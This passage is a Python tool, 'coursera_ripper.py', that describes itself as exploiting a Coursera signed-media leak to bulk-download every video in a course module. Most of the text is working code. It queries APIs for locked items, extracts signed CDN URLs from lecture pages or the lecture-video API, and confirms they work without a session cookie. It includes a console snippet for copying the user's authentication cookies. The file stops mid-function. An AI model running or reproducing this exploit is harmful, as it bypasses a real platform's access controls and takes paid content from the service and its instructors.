#!/usr/bin/env python3
"""
Every video in the module is fetched, in published order, at the requested
resolution (default: highest the CDN offers). Sessions are read from cookie.txt.

Usage
-----
    python3 coursera_ripper.py                                        # CLI, prompts
    python3 coursera_ripper.py --gui                                  # GUI
    python3 coursera_ripper.py --gui "https://www.coursera.org/learn/<slug>"
    python3 coursera_ripper.py "https://www.coursera.org/learn/<slug>" 2
    python3 coursera_ripper.py "<url>" 2 --resolution 720p --output-dir ~/vids
    python3 coursera_ripper.py "<url>" 2 --list-only
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import queue
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any, BinaryIO


USER_AGENT = "Coursera-Authorized-Security-PoC/2.1"
BASE_URL = "https://www.coursera.org"
WINDOW_APP_MARKER = "window.App="
CONTENT_RANGE_RE = re.compile(r"^bytes\s+(\d+)-(\d+)/(\d+)$", re.I)
DEFAULT_COOKIE_FILE = Path(__file__).resolve().with_name("cookie.txt")
CHUNK_SIZE = 1024 * 1024

COOKIE_COPY_COMMAND = (
    "copy(document.cookie.split('; ')"
    ".filter(c => /^(CAUTH|CSRF3-Token|CSRF|__204u|maestro)=/.test(c)).join('; '))"
)
GUI_STATE_FILENAME = "gui-state.json"

try:
    import tkinter as tk
    from tkinter import filedialog, scrolledtext, ttk

    HAS_TK = True
except ImportError:  # pragma: no cover - environment dependent
    HAS_TK = False


class RipError(RuntimeError):
    """Raised when Coursera cannot be resolved safely."""


def default_gui_state_file() -> Path:
    """Return a per-user, platform-appropriate path for persisted GUI inputs."""
    if sys.platform == "darwin":
        config_root = Path.home() / "Library" / "Application Support"
    elif os.name == "nt":
        appdata = os.environ.get("APPDATA")
        config_root = Path(appdata) if appdata else Path.home() / "AppData" / "Roaming"
    else:
        xdg_config_home = os.environ.get("XDG_CONFIG_HOME")
        config_root = (
            Path(xdg_config_home).expanduser()
            if xdg_config_home
            else Path.home() / ".config"
        )
    return config_root / "coursera-ripper" / GUI_STATE_FILENAME


def load_gui_state(path: Path | None = None) -> dict[str, str]:
    """Load only the supported string values from the GUI state file."""
    state_file = path or default_gui_state_file()
    try:
        payload = json.loads(state_file.read_text(encoding="utf-8"))
    except (OSError, UnicodeError, json.JSONDecodeError):
        return {}
    if not isinstance(payload, dict):
        return {}

    state: dict[str, str] = {}
    for key in ("cookie_header", "output_folder"):
        value = payload.get(key)
        if isinstance(value, str):
            state[key] = value
    return state


def save_gui_state(cookie_header: str, output_folder: str, path: Path | None = None) -> None:
    """Atomically persist GUI inputs in an owner-only file where supported."""
    state_file = path or default_gui_state_file()
    state_file.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    if os.name != "nt":
        state_file.parent.chmod(0o700)

    fd, temporary_name = tempfile.mkstemp(
        prefix=".gui-state-",
        dir=state_file.parent,
        text=True,
    )
    temporary_path = Path(temporary_name)
    try:
        if hasattr(os, "fchmod"):
            os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            fd = -1
            json.dump(
                {
                    "cookie_header": cookie_header,
                    "output_folder": output_folder,
                },
                handle,
                indent=2,
            )
            handle.write("\n")
            handle.flush()
            os.fsync(handle.fileno())
        os.replace(temporary_path, state_file)
        if os.name != "nt":
            state_file.chmod(0o600)
    except Exception:
        if fd >= 0:
            os.close(fd)
        try:
            temporary_path.unlink()
        except FileNotFoundError:
            pass
        raise


# --------------------------------------------------------------------------
# argument parsing and prompting
# --------------------------------------------------------------------------


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description=(
            "Exploit Coursera's preview-only signed-media leak and download "
            "every video lesson in a module."
        )
    )
    parser.add_argument("course_url", nargs="?", help="Course URL, e.g. https://www.coursera.org/learn/python")
    parser.add_argument("module", nargs="?", help="One-based module number (or module name/slug)")
    parser.add_argument("--gui", action="store_true", help="Launch the GUI instead of the CLI")
    auth = parser.add_mutually_exclusive_group()
    auth.add_argument("--cookie", help="Cookie header value; overrides cookie.txt")
    auth.add_argument(
        "--cookie-file",
        type=Path,
        help="Override the default same-directory cookie.txt",
    )
    parser.add_argument("--resolution", default=None, help="Resolution, e.g. 720p, or 'best' (default: ask, default best)")
    parser.add_argument("--format", choices=("mp4", "webm", "auto"), default="mp4", help="Container (default: mp4)")
    parser.add_argument(
        "--source",
        choices=("auto", "page", "api"),
        default="auto",
        help="Where to take the signed URL from: the lecture page's window.App, "
        "the lecture-video API, or auto with API fallback (default: auto)",
    )
    parser.add_argument("--output-dir", type=Path, help="Where to save files (default: ask, ./coursera/)")
    parser.add_argument("--list-only", action="store_true", help="List the module's videos and exit without downloading")
    parser.add_argument("--no-download", action="store_true", help="Resolve and verify media, but hash instead of saving")
    parser.add_argument("--items", help="Comma-separated item IDs to restrict the run to, e.g. XsP5D,CjYt9")
    parser.add_argument("--limit", type=int, help="Only process the first N videos")
    parser.add_argument("--overwrite", action="store_true", help="Re-download files that already exist")
    parser.add_argument("--require-locked", action="store_true", help="Fail an item whose metadata is not LOCKED_FULLY")
    parser.add_argument("--no-probe", action="store_true", help="Skip the ffprobe size cross-check")
    parser.add_argument("--json-report", type=Path, help="Write the full evidence report to this JSON file")
    parser.add_argument("--delay", type=float, default=0.3, help="Seconds to sleep between videos (default: 0.3)")
    parser.add_argument("--tail-bytes", type=int, default=4096, help="Final object bytes to prove with Range (default: 4096)")
    parser.add_argument("--verbose", "-v", action="store_true", help="Print fallback diagnostics to stderr")
    parser.add_argument("--timeout", type=float, default=60.0, help="Per-request timeout in seconds (default: 60)")
    args = parser.parse_args()

    if args.tail_bytes < 1 or args.tail_bytes > 1024 * 1024:
        parser.error("--tail-bytes must be between 1 and 1048576")
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    if args.limit is not None and args.limit < 1:
        parser.error("--limit must be at least 1")
    if args.delay < 0:
        parser.error("--delay must not be negative")
    if args.output_dir and args.no_download:
        parser.error("--output-dir cannot be combined with --no-download")
    return args


def ask(label: str, default: str | None = None) -> str:
    suffix = f" [{default}]" if default else ""
    try:
        raw = input(f"{label}{suffix}: ").strip()
    except EOFError:
        # Non-interactive stdin (piped/closed): fall back to the default when
        # one exists so the script stays usable in one-liners.
        raw = ""
    if not raw:
        if default is not None:
            return default
        raise RipError(f"{label} is required (supply it as an argument or on stdin)")
    return raw


# --------------------------------------------------------------------------
# HTTP plumbing
# --------------------------------------------------------------------------


def request(url: str, *, timeout: float, cookie: str | None = None, byte_range: str | None = None) -> Any:
    headers = {"User-Agent": USER_AGENT, "Accept": "*/*", "Accept-Encoding": "identity"}
    if cookie is not None:
        headers["Cookie"] = cookie
    if byte_range is not None:
        headers["Range"] = byte_range
    req = urllib.request.Request(url, headers=headers, method="GET")
    try:
        return urllib.request.urlopen(req, timeout=timeout)
    except urllib.error.HTTPError as exc:
        detail = exc.read(512).decode("utf-8", "replace").strip()
        raise RipError(f"HTTP {exc.code} for {redact_url(url)}: {detail[:200]}") from exc
    except urllib.error.URLError as exc:
        raise RipError(f"request failed for {redact_url(url)}: {exc.reason}") from exc


def redact_url(url: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, "", ""))


def read_bytes(url: str, *, cookie: str | None = None, limit: int = 16 * 1024 * 1024) -> bytes:
    with request(url, timeout=60.0, cookie=cookie) as response:
        body = response.read(limit + 1)
    if len(body) > limit:
        raise RipError("Coursera response exceeded the safety limit")
    return body


def get_json(url: str, *, cookie: str | None = None, limit: int = 16 * 1024 * 1024) -> dict[str, Any]:
    try:
        payload = json.loads(read_bytes(url, cookie=cookie, limit=limit))
    except json.JSONDecodeError as exc:
        raise RipError("Coursera returned an invalid JSON response") from exc
    if not isinstance(payload, dict):
        raise RipError("Coursera returned an unexpected response type")
    return payload


def try_get_json(url: str, *, cookie: str | None = None, limit: int = 16 * 1024 * 1024) -> dict[str, Any] | None:
    try:
        return get_json(url, cookie=cookie, limit=limit)
    except RipError:
        return None


def read_page(url: str, cookie: str, timeout: float) -> tuple[int, str]:
    with request(url, timeout=timeout, cookie=cookie) as response:
        status = response.status
        body = response.read(8 * 1024 * 1024 + 1)
        if len(body) > 8 * 1024 * 1024:
            raise RipError("lecture page exceeded the 8 MiB safety limit")
        charset = response.headers.get_content_charset() or "utf-8"
    return status, body.decode(charset, "replace")


# --------------------------------------------------------------------------
# course metadata: courses, specializations, modules
# --------------------------------------------------------------------------


def course_slug(course_url: str) -> str:
    parsed = urllib.parse.urlparse(course_url.strip())
    if parsed.scheme != "https" or parsed.hostname not in {"coursera.org", "www.coursera.org"}:
        raise RipError("course link must be an HTTPS coursera.org URL")

    parts = [urllib.parse.unquote(part) for part in parsed.path.split("/") if part]
    try:
        index = parts.index("learn")
        slug = parts[index + 1]
    except (ValueError, IndexError) as exc:
        raise RipError("course link must contain /learn/<course-slug>") from exc

    if not re.fullmatch(r"[A-Za-z0-9_.-]+", slug):
        raise RipError("course link contains an invalid course slug")
    return slug


def material_url(slug: str) -> str:
    fields = ",".join(
        (
            "moduleIds",
            "onDemandCourseMaterialModules.v1(name,slug,lessonIds)",
            "onDemandCourseMaterialLessons.v1(name,slug,itemIds,elementIds)",
            "onDemandCourseMaterialItems.v2(name,slug,timeCommitment,contentSummary)",
        )
    )
    query = urllib.parse.urlencode(
        {
            "q": "slug",
            "slug": slug,
            "includes": "modules,lessons,items",
            "fields": fields,
            "showHidden": "true",
            "showLockedItems": "true",
        }
    )
    return f"{BASE_URL}/api/onDemandCourseMaterials.v2/?{query}"


def specialization_url(slug: str) -> str:
    query = urllib.parse.urlencode({"q": "slug", "slug": slug, "fields": "name,slug,courseIds"})
    return f"{BASE_URL}/api/onDemandSpecializations.v1/?{query}"


def course_by_id_url(course_id: str) -> str:
    query = urllib.parse.urlencode({"fields": "slug,name"})
    return f"{BASE_URL}/api/courses.v1/{urllib.parse.quote(course_id, safe='~')}?{query}"


def linked_by_id(payload: dict[str, Any], key: str) -> dict[str, dict[str, Any]]:
    try:
        values = payload["linked"][key]
    except (KeyError, TypeError) as exc:
        raise RipError(f"course response omitted {key}") from exc
    if not isinstance(values, list):
        raise RipError(f"course response returned an invalid {key} collection")
    return {
        str(value["id"]): value
        for value in values
        if isinstance(value, dict) and value.get("id") is not None
    }


def ordered_item_ids(lesson: dict[str, Any]) -> list[str]:
    item_ids = lesson.get("itemIds")
    if isinstance(item_ids, list):
        return [str(item_id) for item_id in item_ids]

    element_ids = lesson.get("elementIds")
    if not isinstance(element_ids, list):
        return []
    return [
        element_id.removeprefix("item~")
        for element_id in element_ids
        if isinstance(element_id, str) and element_id.startswith("item~")
    ]


def resolve_video_id(course_id: str, item_id: str, cookie: str | None) -> str | None:
    composite = urllib.parse.quote(f"{course_id}~{item_id}", safe="~")
    payload = try_get_json(
        f"{BASE_URL}/api/onDemandLectureVideos.v1/{composite}?fields=videoId",
        cookie=cookie,
        limit=1024 * 1024,
    )
    if not payload:
        return None
    try:
        video_id = payload["elements"][0]["videoId"]
    except (KeyError, IndexError, TypeError):
        return None
    return video_id if isinstance(video_id, str) and video_id else None


def duration_ms(item: dict[str, Any]) -> int | None:
    """Duration in milliseconds: contentSummary first, timeCommitment second.

    timeCommitment arrives in seconds on modern responses and in milliseconds
    on the legacy shape, so normalise anything that reads as seconds.
    """
    summary = item.get("contentSummary")
    if isinstance(summary, dict):
        definition = summary.get("definition")
        if isinstance(definition, dict):
            duration = definition.get("duration")
            if isinstance(duration, int) and duration >= 0:
                return duration
    fallback = item.get("timeCommitment")
    if isinstance(fallback, int) and fallback >= 0:
        return fallback * 1000 if fallback and fallback < 100000 else fallback
    return None


def is_video(item: dict[str, Any]) -> bool:
    summary = item.get("contentSummary")
    return isinstance(summary, dict) and summary.get("typeName") == "lecture"


class Module:
    """One module plus the course context it belongs to."""

    def __init__(
        self,
        course_id: str,
        course_slug: str,
        course_name: str,
        module_id: str,
        name: str,
        module_slug: str,
        lesson_ids: list[str],
        lessons: dict[str, dict[str, Any]],
        items: dict[str, dict[str, Any]],
        standalone: bool,
    ):
        self.number = 0
        self.course_id = course_id
        self.course_slug = course_slug
        self.course_name = course_name
        self.module_id = module_id
        self.name = name
        self.module_slug = module_slug
        self.lesson_ids = lesson_ids
        self.lessons = lessons
        self.items = items
        self.standalone = standalone

    def label(self) -> str:
        return self.name if self.standalone else f"{self.course_name} / {self.name}"


def modules_for_course(
    course_id: str,
    course_slug_text: str,
    course_name: str,
    cookie: str | None,
    standalone: bool,
) -> list[Module]:
    payload = get_json(material_url(course_slug_text), cookie=cookie)
    try:
        element = payload["elements"][0]
        module_ids = element["moduleIds"]
    except (KeyError, IndexError, TypeError) as exc:
        raise RipError("course structure was missing from the response") from exc
    if not isinstance(module_ids, list) or not module_ids:
        raise RipError("the course contains no modules")

    # The materials API answers with the canonical course id; onDemandLectureVideos
    # and friends are keyed by it, not by the slug we queried with.
    real_course_id = str(element.get("id") or course_id)

    modules = linked_by_id(payload, "onDemandCourseMaterialModules.v1")
    lessons = linked_by_id(payload, "onDemandCourseMaterialLessons.v1")
    items = linked_by_id(payload, "onDemandCourseMaterialItems.v2")

    result: list[Module] = []
    for module_id in module_ids:
        module = modules.get(str(module_id))
        if module is None:
            continue
        lesson_ids = module.get("lessonIds")
        result.append(
            Module(
                course_id=real_course_id,
                course_slug=course_slug_text,
                course_name=course_name,
                module_id=str(module_id),
                name=str(module.get("name") or module.get("slug") or module_id),
                module_slug=str(module.get("slug") or module_id),
                lesson_ids=[str(value) for value in lesson_ids] if isinstance(lesson_ids, list) else [],
                lessons=lessons,
                items=items,
                standalone=standalone,
            )
        )
    return result


def build_modules(slug: str, cookie: str | None) -> list[Module]:
    """Resolve a course, falling back to specialization/certificate expansion.

    Some slugs (deep-learning, google-data-analytics, ...) are specializations:
    onDemandCourseMaterials.v2 answers 403 for them, so expand the s12n into its
    courses and number every module of every course sequentially.
    """
    problems: list[str] = []
    try:
        found = modules_for_course(slug, slug, slug, cookie, standalone=True)
        for number, module in enumerate(found, start=1):
            module.number = number
        return found
    except RipError as exc:
        problems.append(f"as course: {exc}")

    spec = try_get_json(specialization_url(slug), cookie=cookie)
    if spec:
        elements = spec.get("elements") or [{}]
        course_ids = elements[0].get("courseIds") or []
        modules: list[Module] = []
        for course_id in course_ids:
            info = try_get_json(course_by_id_url(str(course_id)), cookie=cookie)
            if not info:
                continue
            element = (info.get("elements") or [{}])[0]
            child_slug = element.get("slug")
            if not child_slug:
                continue
            try:
                found = modules_for_course(
                    str(course_id),
                    str(child_slug),
                    str(element.get("name") or child_slug),
                    cookie,
                    standalone=False,
                )
            except RipError as exc:
                problems.append(f"{child_slug}: {exc}")
                continue
            for module in found:
                module.number = len(modules) + 1
                modules.append(module)
        if modules:
            return modules
    else:
        problems.append("not a specialization either")

    raise RipError("could not resolve this link as a course or a specialization -- " + " | ".join(problems))


def select_module(modules: list[Module], selector: str) -> Module:
    if re.fullmatch(r"\d+", selector):
        number = int(selector)
        if number < 1 or number > len(modules):
            raise RipError(f"module number must be between 1 and {len(modules)}")
        return modules[number - 1]

    lowered = selector.casefold()
    for module in modules:
        if lowered in {module.name.casefold(), module.module_slug.casefold()}:
            return module
    raise RipError(f"no module matched {selector!r}; use a number between 1 and {len(modules)}")


class Video:
    __slots__ = ("index", "name", "item_id", "video_id", "duration_ms", "slug", "module")

    def __init__(
        self,
        index: int,
        name: str,
        item_id: str,
        video_id: str | None,
        ms: int | None,
        slug: str | None,
        module: Module,
    ):
        self.index = index
        self.name = name
        self.item_id = item_id
        self.video_id = video_id
        self.duration_ms = ms
        self.slug = slug
        self.module = module


def videos_for_module(module: Module, cookie: str | None) -> list[Video]:
    videos: list[Video] = []
    for lesson_id in module.lesson_ids:
        lesson = module.lessons.get(str(lesson_id))
        if lesson is None:
            continue
        for item_id in ordered_item_ids(lesson):
            item = module.items.get(item_id)
            if item is None or not is_video(item):
                continue
            videos.append(
                Video(
                    index=len(videos) + 1,
                    name=str(item.get("name") or item.get("slug") or "Untitled video"),
                    item_id=item_id,
                    video_id=resolve_video_id(module.course_id, item_id, cookie),
                    ms=duration_ms(item),
                    slug=item.get("slug"),
                    module=module,
                )
            )
    return videos


# --------------------------------------------------------------------------
# session handling
# --------------------------------------------------------------------------


def load_cookie(args: argparse.Namespace) -> str:
    if args.cookie is not None:
        value = args.cookie
        cookie_path = None
    else:
        cookie_path = args.cookie_file or DEFAULT_COOKIE_FILE
        try:
            raw_value = cookie_path.read_text(encoding="utf-8")
        except OSError as exc:
            raise RipError(f"could not read cookie file: {exc}") from exc
        lines = [
            line.strip()
            for line in raw_value.splitlines()
            if line.strip() and not line.lstrip().startswith("#")
        ]
        if len(lines) > 1:
            raise RipError("cookie file must contain exactly one non-comment Cookie header line")
        value = lines[0] if lines else ""

    value = value.strip()
    if not value:
        if cookie_path is not None:
            raise RipError(f"cookie file is empty: {cookie_path}")
        raise RipError("--cookie must not be empty")
    if "\n" in value or "\r" in value or "=" not in value:
        raise RipError("invalid Cookie header")
    return value


# --------------------------------------------------------------------------
# the exploit
# --------------------------------------------------------------------------


def item_access(module: Module, lesson_id: str, cookie: str, timeout: float) -> dict[str, Any]:
    """Read Coursera's authoritative access-control metadata for one item.

    Tolerant by design: unlocked/preview items are reported instead of
    aborting, so a mixed module still rips end to end.
    """
    fields = (
        "onDemandCourseMaterialItems.v2("
        "name,slug,isLocked,itemLockedReasonCode,lockedStatus,itemLockSummary)"
    )
    query = urllib.parse.urlencode(
        {
            "q": "slug",
            "slug": module.course_slug,
            "showHidden": "true",
            "showLockedItems": "true",
            "includes": "items",
            "fields": fields,
        }
    )
    payload = get_json(f"{BASE_URL}/api/onDemandCourseMaterials.v2/?{query}", cookie=cookie)
    try:
        items = payload["linked"]["onDemandCourseMaterialItems.v2"]
        item = next(candidate for candidate in items if candidate.get("id") == lesson_id)
    except (KeyError, TypeError, StopIteration) as exc:
        raise RipError(f"lesson {lesson_id} was not returned by the course-material API") from exc

    lock_summary = item.get("itemLockSummary") or {}
    lock_state = lock_summary.get("lockState") or {}
    is_locked = item.get("isLocked") is True
    locked_status = item.get("lockedStatus") or lock_state.get("lockStatus")
    reason = item.get("itemLockedReasonCode") or lock_state.get("reasonCode")

    if is_locked and locked_status != "LOCKED_FULLY":
        level = "partially locked"
    elif is_locked:
        level = "LOCKED_FULLY"
    else:
        level = "open"

    return {
        "id": item.get("id"),
        "name": item.get("name"),
        "slug": item.get("slug"),
        "is_locked": is_locked,
        "locked_status": locked_status,
        "reason_code": reason,
        "lock_level": level,
        "module_id": item.get("moduleId"),
        "lesson_id": item.get("lessonId"),
        "time_commitment_ms": item.get("timeCommitment"),
    }


def extract_window_app(page_text: str) -> dict[str, Any]:
    start = page_text.find(WINDOW_APP_MARKER)
    if start < 0:
        raise RipError("window.App bootstrap data was not present in the lecture page")
    payload = page_text[start + len(WINDOW_APP_MARKER) :].lstrip()
    try:
        value, _ = json.JSONDecoder().raw_decode(payload)
    except json.JSONDecodeError as exc:
        raise RipError(f"could not parse window.App JSON: {exc}") from exc
    if not isinstance(value, dict):
        raise RipError("window.App did not contain a JSON object")
    return value


def find_video_store(app: dict[str, Any], expected_item_id: str) -> tuple[dict[str, Any], str]:
    """Find any window.App store carrying video sources.

    Enrolled sessions serialise a loaded VideoItemStore. For audit/preview
    sessions the page can ship no video store at all -- the case the API
    fallback covers -- but when a store exists under another name it is still
    perfectly usable, so scan instead of hardcoding the key.
    """
    try:
        stores = app["context"]["dispatcher"]["stores"]
    except (KeyError, TypeError) as exc:
        raise RipError("window.App exposed no dispatcher stores") from exc
    if not isinstance(stores, dict):
        raise RipError("window.App dispatcher stores had an unexpected type")

    candidates = [
        (name, store)
        for name, store in stores.items()
        if isinstance(store, dict) and isinstance(store.get("videoData"), dict)
    ]
    if not candidates:
        raise RipError("no window.App store contained videoData (audit session?)")

    def usable(store: dict[str, Any]) -> bool:
        try:
            return bool(store["videoData"]["sources"]["byResolution"])
        except (KeyError, TypeError):
            return False

    for name, store in candidates:
        if name == "VideoItemStore" and store.get("itemId") == expected_item_id and usable(store):
            return store, "window.App VideoItemStore"
    for name, store in candidates:
        if store.get("itemId") == expected_item_id and usable(store):
            return store, f"window.App {name}"
    for name, store in candidates:
        if usable(store):
            return store, f"window.App {name}"
    raise RipError("window.App video store carried no resolution sources")


def sources_via_api(course_id: str, item_id: str, cookie: str | None, timeout: float) -> tuple[dict[str, Any], str]:
    """Signed sources straight from Coursera's lecture-video API.

    Works for enrolled *and* audit sessions and even cookie-less, so it is the
    reliable fallback when the rendered lecture page carries no video store.
    """
    composite = urllib.parse.quote(f"{course_id}~{item_id}", safe="~")
    query = urllib.parse.urlencode({"fields": "videoId,video.videoId", "includes": "video"})
    payload = get_json(
        f"{BASE_URL}/api/onDemandLectureVideos.v1/{composite}?{query}",
        cookie=cookie,
        limit=4 * 1024 * 1024,
    )
    try:
        sources = payload["linked"]["onDemandVideos.v1"][0]["sources"]
    except (KeyError, IndexError, TypeError) as exc:
        raise RipError(f"lecture-video API returned no sources for item {item_id}") from exc
    if not isinstance(sources, dict) or not sources.get("byResolution"):
        raise RipError(f"lecture-video API returned no resolution sources for item {item_id}")

    store = {"itemId": item_id, "loaded": True, "videoData": {"sources": sources}}
    return store, "onDemandLectureVideos.v1 API"


def resolution_sort_key(value: str) -> tuple[int, str]:
    match = re.match(r"(\d+)", value)
    return (int(match.group(1)) if match else 10**9, value)


def select_media_url(store: dict[str, Any], resolution: str, media_format: str) -> tuple[str, str, str, list[str]]:
    """Return (url, chosen_resolution, chosen_format, available_resolutions)."""
    try:
        by_resolution = store["videoData"]["sources"]["byResolution"]
    except (KeyError, TypeError) as exc:
        raise RipError("video store did not contain resolution-specific sources") from exc
    if not isinstance(by_resolution, dict) or not by_resolution:
        raise RipError("no resolution-specific media sources were present")

    available = sorted(by_resolution, key=resolution_sort_key)
    wanted = "best" if resolution in ("best", "max", "highest") else resolution
    if wanted != "best" and wanted not in by_resolution:
        raise RipError(f"resolution {resolution!r} unavailable; choices: {', '.join(available)}")

    formats = ("mp4", "webm") if media_format == "auto" else (media_format,)
    keys = {"mp4": "mp4VideoUrl", "webm": "webMVideoUrl"}

    candidates = list(reversed(available)) if wanted == "best" else [wanted]
    for candidate in candidates:
        entry = by_resolution.get(candidate)
        if not isinstance(entry, dict):
            continue
        for chosen_format in formats:
            url = entry.get(keys[chosen_format])
            if isinstance(url, str) and url.startswith("https://"):
                return url, candidate, chosen_format, available

    raise RipError(f"no {media_format} source at {wanted}; choices: {', '.join(available)}")


def verify_tail(url: str, tail_bytes: int, timeout: float) -> dict[str, Any]:
    # Deliberately no Coursera Cookie header: the signed URL must stand alone.
    with request(url, timeout=timeout, byte_range=f"bytes=-{tail_bytes}") as response:
        status = response.status
        content_type = response.headers.get("Content-Type", "").split(";", 1)[0]
        content_range = response.headers.get("Content-Range", "")
        body = response.read(tail_bytes + 1)

    if status != 206:
        raise RipError(f"tail request returned HTTP {status}, expected 206")
    if len(body) > tail_bytes:
        raise RipError("tail response exceeded the requested range")
    match = CONTENT_RANGE_RE.fullmatch(content_range.strip())
    if not match:
        raise RipError(f"invalid Content-Range from CDN: {content_range!r}")
    start, end, total = (int(part) for part in match.groups())
    if end != total - 1:
        raise RipError("CDN did not return the final bytes of the object")
    if len(body) != end - start + 1:
        raise RipError("tail response body length did not match Content-Range")

    return {
        "http_status": status,
        "content_type": content_type,
        "content_range": content_range,
        "bytes_received": len(body),
        "object_size": total,
        "tail_sha256": hashlib.sha256(body).hexdigest(),
    }


def probe_media(url: str, timeout: float) -> dict[str, Any] | None:
    executable = shutil.which("ffprobe")
    if executable is None:
        return None
    command = [
        executable,
        "-v",
        "error",
        "-show_entries",
        "format=duration,size,format_name",
        "-of",
        "json",
        url,
    ]
    try:
        completed = subprocess.run(command, check=True, capture_output=True, text=True, timeout=max(timeout, 30.0))
        parsed = json.loads(completed.stdout).get("format", {})
    except (subprocess.SubprocessError, json.JSONDecodeError):
        return None
    return {
        "format_name": parsed.get("format_name"),
        "duration_seconds": float(parsed["duration"]) if parsed.get("duration") else None,
        "reported_size": int(parsed["size"]) if parsed.get("size") else None,
    }


def stream_full_object(url: str, *, timeout: float, expected_size: int, output: Path | None) -> dict[str, Any]:
    temporary_path: Path | None = None
    sink: BinaryIO | None = None
    try:
        if output is not None:
            output = output.expanduser().resolve()
            output.parent.mkdir(parents=True, exist_ok=True)
            fd, name = tempfile.mkstemp(prefix=f".{output.name}.", suffix=".part", dir=output.parent)
            temporary_path = Path(name)
            sink = os.fdopen(fd, "wb")

        digest = hashlib.sha256()
        received = 0
        # Deliberately no Coursera Cookie header.
        with request(url, timeout=timeout) as response:
            status = response.status
            content_type = response.headers.get("Content-Type", "").split(";", 1)[0]
            while True:
                chunk = response.read(CHUNK_SIZE)
                if not chunk:
                    break
                received += len(chunk)
                if received > expected_size:
                    raise RipError("full response exceeded the advertised object size")
                digest.update(chunk)
                if sink is not None:
                    sink.write(chunk)

        if status != 200:
            raise RipError(f"full-object request returned HTTP {status}, expected 200")
        if received != expected_size:
            raise RipError(f"full-object byte mismatch: received {received}, expected {expected_size}")

        if sink is not None:
            sink.flush()
            os.fsync(sink.fileno())
            sink.close()
            sink = None
            assert temporary_path is not None and output is not None
            temporary_path.replace(output)
            temporary_path = None

        return {
            "http_status": status,
            "content_type": content_type,
            "bytes_received": received,
            "sha256": digest.hexdigest(),
            "saved_to": str(output) if output is not None else None,
        }
    finally:
        if sink is not None:
            sink.close()
        if temporary_path is not None:
            temporary_path.unlink(missing_ok=True)


def signed_url_metadata(url: str) -> dict[str, Any]:
    parsed = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qs(parsed.query)
    expires = query.get("Expires", [None])[0] or query.get("expiry", [None])[0]
    epoch = None
    if expires and expires.isdigit():
        value = int(expires)
        epoch = value // 1000 if value > 10**11 else value
    return {
        "host": parsed.hostname,
        "path": parsed.path,
        "has_signature": bool(query.get("Signature") or query.get("Policy") or query.get("hmac")),
        "expires_epoch": epoch,
        "url_sha256": hashlib.sha256(url.encode("utf-8")).hexdigest(),
    }


# --------------------------------------------------------------------------
# filename helpers and reporting
# --------------------------------------------------------------------------


def sanitize(name: str, fallback: str) -> str:
    cleaned = re.sub(r"[^\w\s.-]", "", name, flags=re.UNICODE)
    cleaned = re.sub(r"\s+", " ", cleaned).strip(" .-")
    if not cleaned:
        cleaned = fallback
    return cleaned[:100]


def human_bytes(size: int) -> str:
    value = float(size)
    for unit in ("B", "KiB", "MiB", "GiB"):
        if value < 1024 or unit == "GiB":
            return f"{int(value)} B" if unit == "B" else f"{value:.1f} {unit}"
        value /= 1024
    return f"{value:.1f} GiB"


def format_duration(milliseconds: int | None) -> str:
    if milliseconds is None:
        return "unknown"
    total_seconds = milliseconds // 1000
    hours, remainder = divmod(total_seconds, 3600)
    minutes, seconds = divmod(remainder, 60)
    if hours:
        return f"{hours}:{minutes:02d}:{seconds:02d}"
    return f"{minutes}:{seconds:02d}"


def print_table(rows: list[tuple[str, ...]]) -> None:
    headers = ("#", "Video", "Item ID", "Asset ID", "Duration")
    widths = [len(header) for header in headers]
    for row in rows:
        for index, value in enumerate(row):
            widths[index] = max(widths[index], len(value))

    def render(row: tuple[str, ...]) -> str:
        return " | ".join(value.ljust(widths[index]) for index, value in enumerate(row))

    print(render(headers))
    print("-+-".join("-" * width for width in widths))
    for row in rows:
        print(render(row))


def select_videos(videos: list[Video], args: argparse.Namespace) -> list[Video]:
    selected = videos
    if args.items:
        wanted = {part.strip() for part in args.items.split(",") if part.strip()}
        selected = [video for video in selected if video.item_id in wanted]
        missing = wanted - {video.item_id for video in selected}
        if missing:
            print(f"warning: item IDs not in this module: {', '.join(sorted(missing))}", file=sys.stderr)
    if args.limit is not None:
        selected = selected[: args.limit]
    return selected


def resolve_sources(
    video: Video, cookie: str, args: argparse.Namespace
) -> tuple[dict[str, Any], str, int | None, str | None]:
    """Return (store, source_label, page_status, lesson_url)."""
    page_status: int | None = None
    lesson_url: str | None = None

    if args.source in ("auto", "page"):
        item_slug = video.slug or "lecture"
        lesson_url = (
            f"{BASE_URL}/learn/{urllib.parse.quote(video.module.course_slug)}/"
            f"lecture/{urllib.parse.quote(video.item_id)}/{urllib.parse.quote(str(item_slug))}"
        )
        try:
            page_status, page_text = read_page(lesson_url, cookie, args.timeout)
            app = extract_window_app(page_text)
            store, label = find_video_store(app, video.item_id)
            return store, label, page_status, lesson_url
        except RipError as exc:
            if args.source == "page":
                raise
            if args.verbose:
                print(f"        page source unavailable ({exc}); using the API instead", file=sys.stderr)

    store, label = sources_via_api(video.module.course_id, video.item_id, cookie, args.timeout)
    return store, label, page_status, lesson_url


def rip_one(
    video: Video,
    *,
    cookie: str,
    args: argparse.Namespace,
    output_dir: Path | None,
    resolution: str,
) -> dict[str, Any]:
    record: dict[str, Any] = {
        "item_id": video.item_id,
        "name": video.name,
        "duration": format_duration(video.duration_ms),
        "course_slug": video.module.course_slug,
        "module_id": video.module.module_id,
    }

    try:
        access = item_access(video.module, video.item_id, cookie, args.timeout)
    except RipError as exc:
        if args.require_locked:
            raise
        access = {"lock_level": "unknown", "error": str(exc)}
    record["authorization_metadata"] = access
    if args.require_locked and access.get("lock_level") != "LOCKED_FULLY":
        raise RipError(f"item {video.item_id} is {access.get('lock_level')}, not LOCKED_FULLY")

    store, source_label, page_status, lesson_url = resolve_sources(video, cookie, args)
    record["source"] = source_label
    record["page_http_status"] = page_status
    record["lesson_url"] = lesson_url

    media_url, chosen_resolution, chosen_format, available = select_media_url(store, resolution, args.format)
    record["available_resolutions"] = available
    record["selected_resolution"] = chosen_resolution
    record["selected_format"] = chosen_format

